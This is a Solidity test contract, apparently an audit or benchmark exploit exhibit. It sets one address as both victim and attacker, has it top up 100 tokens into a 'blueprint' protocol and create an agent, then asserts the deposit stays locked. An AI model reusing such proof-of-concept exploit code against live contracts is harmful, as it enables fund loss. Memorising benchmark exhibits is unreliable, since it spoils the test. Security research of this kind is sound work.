// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_511_L10_r1 is ExhibitHarness {
    address constant ALICE = address(0xA11CE);
    bytes32 constant PROJECT_ID = bytes32(uint256(1));
    MockERC721 nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(ALICE);
        _attacker(ALICE);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        vm.startPrank(ALICE);
        mockToken.approve(address(blueprint), 100e18);
        blueprint.userTopUp(address(mockToken), 100e18);
        vm.stopPrank();

        vm.prank(ALICE);
        blueprint.createAgentWithWhitelistUsers(
            PROJECT_ID, "proposal", address(0), "server", 1
        );

        uint256 credited = blueprint.userTopUpMp(ALICE, address(mockToken));
        assertEq(credited, 100e18, "top-up should remain locked");
    }

    function _setup() private {
        address[] memory wl = new address[](1);
        wl[0] = ALICE;
        blueprint.setWhitelistAddresses(wl);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ALICE, 1);
        mockToken.mint(ALICE, 100e18);
    }
}
